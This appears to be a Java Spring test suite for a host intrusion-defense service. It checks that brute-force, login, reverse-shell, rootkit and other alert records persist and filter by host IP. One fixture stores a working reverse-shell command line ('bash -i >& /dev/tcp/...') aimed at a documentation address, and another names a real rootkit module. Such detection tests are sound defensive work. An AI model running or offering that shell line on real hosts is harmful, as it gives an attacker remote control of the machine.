package com.agentstudy.hostdefense.intrusion;

import static org.assertj.core.api.Assertions.assertThat;
import static org.springframework.test.web.servlet.request.MockMvcRequestBuilders.get;
import static org.springframework.test.web.servlet.result.MockMvcResultMatchers.jsonPath;
import static org.springframework.test.web.servlet.result.MockMvcResultMatchers.status;

import java.time.Instant;
import java.util.List;
import java.util.UUID;

import com.agentstudy.hostdefense.active.ApplicationWhitelistViolation;
import com.agentstudy.hostdefense.active.BufferOverflowDefense;
import com.agentstudy.hostdefense.active.DdosAttackDefense;
import com.agentstudy.hostdefense.active.DiskFormatBlock;
import com.agentstudy.hostdefense.active.ExternalDeviceControl;
import com.agentstudy.hostdefense.active.PingAttackDefense;
import com.agentstudy.hostdefense.active.ProcessProtectionEvent;
import com.agentstudy.hostdefense.finding.HostDefenseItem;
import com.agentstudy.hostdefense.finding.HostDefenseQueryController;
import com.agentstudy.hostdefense.finding.HostDefenseQueryService;
import com.agentstudy.hostdefense.HostDefenseAlertSeverity;
import jakarta.persistence.EntityManager;
import org.junit.jupiter.api.Test;
import org.springframework.beans.factory.annotation.Autowired;
import org.springframework.boot.test.autoconfigure.orm.jpa.DataJpaTest;
import org.springframework.context.annotation.Import;
import org.springframework.jdbc.core.JdbcTemplate;
import org.springframework.test.context.TestPropertySource;
import org.springframework.test.web.servlet.setup.MockMvcBuilders;

/** 使用内存数据库验证五类入侵防御记录均按主机 IP 持久化并可检索。 */
@DataJpaTest
@Import(HostDefenseQueryService.class)
@TestPropertySource(properties = {
        "spring.datasource.url=jdbc:h2:mem:host-defense-test;DB_CLOSE_DELAY=-1",
        "spring.datasource.driver-class-name=org.h2.Driver",
        "spring.datasource.username=sa",
        "spring.datasource.password=",
        "spring.jpa.hibernate.ddl-auto=create-drop"
})
class HostIntrusionRepositoryTests {

    private static final String HOST_IP = "192.0.2.10";

    private static final String OTHER_HOST_IP = "192.0.2.11";

    @Autowired
    private BruteForceAttackRepository bruteForceAttackRepository;

    @Autowired
    private IllegalIpLoginRepository illegalIpLoginRepository;

    @Autowired
    private IllegalAccountLoginRepository illegalAccountLoginRepository;

    @Autowired
    private ReverseShellDetectionRepository reverseShellDetectionRepository;

    @Autowired
    private RootkitDetectionRepository rootkitDetectionRepository;

    @Autowired
    private HostDefenseQueryService queryService;

    @Autowired
    private JdbcTemplate jdbc;

    @Autowired
    private EntityManager entityManager;

    @Test
    void aggregatesAllTwelveOpenDefenseTypesAndFiltersHostsWithoutChangingTotals() {
        createAssets();
        Instant now = Instant.parse("2026-12-28T00:00:00Z");
        List.of(
                new BruteForceAttack(HOST_IP, HostDefenseAlertSeverity.HIGH, now,
                        "198.51.100.8", "SSH", 22, "test-account", 10, null),
                new IllegalIpLogin(HOST_IP, HostDefenseAlertSeverity.HIGH, now,
                        "198.51.100.8", "test-account", "PASSWORD", null, null),
                new IllegalAccountLogin(HOST_IP, HostDefenseAlertSeverity.HIGH, now,
                        "test-account", "198.51.100.8", "PASSWORD", "TEST", null),
                new ReverseShellDetection(HOST_IP, HostDefenseAlertSeverity.HIGH, now,
                        "test-process", 1, null, "198.51.100.8", 4444, null, null),
                new RootkitDetection(HOST_IP, HostDefenseAlertSeverity.HIGH, now,
                        "test-rootkit", "TEST", null, null, null),
                new DdosAttackDefense(HOST_IP, HostDefenseAlertSeverity.HIGH, now,
                        "198.51.100.8", "TEST", "TCP", 443, 100L, 1.0, null),
                new ApplicationWhitelistViolation(HOST_IP, HostDefenseAlertSeverity.HIGH, now,
                        "test-process", null, null, null, "BLOCKED", null),
                new ExternalDeviceControl(HOST_IP, HostDefenseAlertSeverity.HIGH, now,
                        "USB", "test-device", null, null, null, "BLOCKED", null),
                new PingAttackDefense(HOST_IP, HostDefenseAlertSeverity.HIGH, now,
                        "198.51.100.8", "TEST", 64, 100L, 10L, "RATE_LIMITED", null),
                new BufferOverflowDefense(HOST_IP, HostDefenseAlertSeverity.HIGH, now,
                        "test-process", 1, "test-module", "TEST", null),
                new DiskFormatBlock(HOST_IP, HostDefenseAlertSeverity.HIGH, now,
                        "/dev/test", null, "test-process", "test-account", null),
                new ProcessProtectionEvent(HOST_IP, HostDefenseAlertSeverity.HIGH, now,
                        "test-process", 1, "TEST", "test-source", 2, null))
                .forEach(entityManager::persist);
        entityManager.persist(new DdosAttackDefense(HOST_IP, HostDefenseAlertSeverity.HIGH, now,
                "198.51.100.9", "TEST", "TCP", 443, 100L, 1.0, null));
        entityManager.persist(new BruteForceAttack("192.0.2.99", HostDefenseAlertSeverity.HIGH, now,
                "198.51.100.8", "SSH", 22, "test-account", 10, null));
        entityManager.flush();
        for (String state : List.of("BLOCKED", "RESOLVED", "IGNORED")) {
            BruteForceAttack excluded = new BruteForceAttack(OTHER_HOST_IP, HostDefenseAlertSeverity.LOW, now,
                    "198.51.100.8", "SSH", 22, "excluded", 1, null);
            entityManager.persist(excluded);
            entityManager.flush();
            jdbc.update("UPDATE brute_force_attacks SET status = ? WHERE id = ?", state, excluded.getId());
        }

        var overview = queryService.overview(null);
        assertThat(overview.items()).extracting(item -> item.total())
                .containsExactly(2L, 1L, 1L, 1L, 1L, 2L, 1L, 1L, 1L, 1L, 1L, 1L);
        assertThat(overview.hosts()).hasSize(3);
        assertThat(overview.hosts()).filteredOn(host -> host.hostIp().equals(HOST_IP))
                .singleElement().satisfies(host -> {
                    assertThat(host.findingCount()).isEqualTo(13);
                    assertThat(host.hostGroup()).isEqualTo("教学");
                    assertThat(host.tags()).containsExactly("数据库", "课程资源");
                });
        assertThat(overview.hosts()).filteredOn(host -> host.hostIp().equals(OTHER_HOST_IP))
                .singleElement().satisfies(host -> assertThat(host.findingCount()).isZero());
        assertThat(overview.hosts()).filteredOn(host -> host.hostIp().equals("192.0.2.99"))
                .singleElement().satisfies(host -> assertThat(host.hostId()).isNull());
        for (HostDefenseItem item : HostDefenseItem.values()) {
            var selected = queryService.overview(item);
            assertThat(selected.items()).isEqualTo(overview.items());
            assertThat(selected.selectedItem()).isEqualTo(item);
            assertThat(selected.hosts()).hasSize(item == HostDefenseItem.BRUTE_FORCE ? 2 : 1)
                    .allSatisfy(host -> assertThat(host.findingCount())
                            .isEqualTo(item == HostDefenseItem.DDOS ? 2 : 1));
        }
    }

    @Test
    void returnsRealZeroCountsAndRejectsUnknownDefenseItems() throws Exception {
        createAssets();
        var overview = queryService.overview(null);
        assertThat(overview.items()).hasSize(12).allSatisfy(item -> assertThat(item.total()).isZero());
        assertThat(overview.hosts()).hasSize(2).allSatisfy(host -> assertThat(host.findingCount()).isZero());
        for (HostDefenseItem item : HostDefenseItem.values()) {
            assertThat(queryService.overview(item).hosts()).isEmpty();
        }
        var mvc = MockMvcBuilders.standaloneSetup(new HostDefenseQueryController(queryService)).build();
        mvc.perform(get("/host-defense/hosts").param("item", "DDOS"))
                .andExpect(status().isOk())
                .andExpect(jsonPath("$.selectedItem").value("DDOS"))
                .andExpect(jsonPath("$.hosts").isEmpty())
                .andExpect(jsonPath("$.items.length()").value(12));
        mvc.perform(get("/host-defense/hosts").param("item", "unknown"))
                .andExpect(status().isBadRequest());
    }

    private void createAssets() {
        jdbc.execute("""
                CREATE TABLE IF NOT EXISTS hosts (
                    id UUID PRIMARY KEY, hostname VARCHAR(255), ip_address VARCHAR(45),
                    host_group VARCHAR(100), tags VARCHAR(2000))
                """);
        jdbc.update("INSERT INTO hosts VALUES (?, ?, ?, ?, ?)",
                UUID.randomUUID(), "teaching-db", HOST_IP, "教学", "数据库;课程资源");
        jdbc.update("INSERT INTO hosts VALUES (?, ?, ?, ?, ?)",
                UUID.randomUUID(), "library-web", OTHER_HOST_IP, null, null);
    }

    /** 确认五类入侵防御记录都能按主机 IP 写入并读取，且时间戳与默认状态正确。 */
    @Test
    void storesEveryIntrusionTypeForHostIp() {
        Instant detectedAt = Instant.parse("2026-12-27T09:00:00Z");

        BruteForceAttack bruteForce = bruteForceAttackRepository.saveAndFlush(new BruteForceAttack(
                HOST_IP, HostDefenseAlertSeverity.HIGH, detectedAt,
                "198.51.100.8", "SSH", 22, "root", 120, null));
        IllegalIpLogin illegalIp = illegalIpLoginRepository.saveAndFlush(new IllegalIpLogin(
                HOST_IP, HostDefenseAlertSeverity.MEDIUM, detectedAt,
                "203.0.113.9", "ops", "PASSWORD", "Unknown region", null));
        IllegalAccountLogin illegalAccount = illegalAccountLoginRepository.saveAndFlush(new IllegalAccountLogin(
                HOST_IP, HostDefenseAlertSeverity.HIGH, detectedAt,
                "guest01", "203.0.113.9", "PASSWORD", "ACCOUNT_NOT_EXIST", null));
        ReverseShellDetection reverseShell = reverseShellDetectionRepository.saveAndFlush(new ReverseShellDetection(
                HOST_IP, HostDefenseAlertSeverity.CRITICAL, detectedAt,
                "bash", 4242, "nginx", "198.51.100.8", 4444, "bash -i >& /dev/tcp/198.51.100.8/4444 0>&1", null));
        RootkitDetection rootkit = rootkitDetectionRepository.saveAndFlush(new RootkitDetection(
                HOST_IP, HostDefenseAlertSeverity.CRITICAL, detectedAt,
                "Diamorphine", "KERNEL_MODULE", "/lib/modules/diamorphine.ko", "diamorphine", null));

        assertThat(bruteForceAttackRepository.findByHostIp(HOST_IP))
                .singleElement()
                .satisfies(record -> {
                    assertThat(record.getId()).isEqualTo(bruteForce.getId());
                    assertThat(record.getAttemptCount()).isEqualTo(120);
                    assertThat(record.getStatus()).isEqualTo(IntrusionStatus.OPEN);
                    assertThat(record.getDetectedAt()).isEqualTo(detectedAt);
                    assertThat(record.getCreatedAt()).isNotNull();
                    assertThat(record.getUpdatedAt()).isNotNull();
                });
        assertThat(illegalIpLoginRepository.findByHostIp(HOST_IP))
                .singleElement()
                .extracting(IllegalIpLogin::getSourceIp)
                .isEqualTo("203.0.113.9");
        assertThat(illegalAccountLoginRepository.findByHostIp(HOST_IP))
                .singleElement()
                .satisfies(record -> {
                    assertThat(record.getId()).isEqualTo(illegalAccount.getId());
                    assertThat(record.getAccountReason()).isEqualTo("ACCOUNT_NOT_EXIST");
                });
        assertThat(reverseShellDetectionRepository.findByHostIp(HOST_IP))
                .singleElement()
                .satisfies(record -> {
                    assertThat(record.getId()).isEqualTo(reverseShell.getId());
                    assertThat(record.getRemotePort()).isEqualTo(4444);
                });
        assertThat(rootkitDetectionRepository.findByHostIp(HOST_IP))
                .singleElement()
                .extracting(RootkitDetection::getKernelModule)
                .isEqualTo("diamorphine");
    }

    /** 确认查询只返回目标主机 IP 的记录，不会混入其他主机的数据。 */
    @Test
    void filtersIntrusionsByHostIp() {
        rootkitDetectionRepository.saveAndFlush(new RootkitDetection(
                OTHER_HOST_IP, HostDefenseAlertSeverity.LOW, null,
                "示例 rootkit", "USERLAND", null, null, null));

        assertThat(rootkitDetectionRepository.findByHostIp(HOST_IP)).isEmpty();
        assertThat(rootkitDetectionRepository.findByHostIp(OTHER_HOST_IP)).hasSize(1);
    }
}